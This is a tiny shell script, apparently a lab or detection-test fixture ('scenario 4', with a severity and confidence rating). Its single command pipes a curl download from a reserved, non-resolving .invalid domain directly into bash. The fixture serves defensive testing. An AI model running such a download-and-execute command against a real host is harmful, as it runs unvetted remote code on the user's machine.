#!/bin/sh
# Lab scenario 4: a download piped to a shell (medium severity, medium
# confidence). Harmless: the reserved .invalid domain never resolves and this
# file is never executed.
curl -sSL https://example.invalid/tool.sh | bash
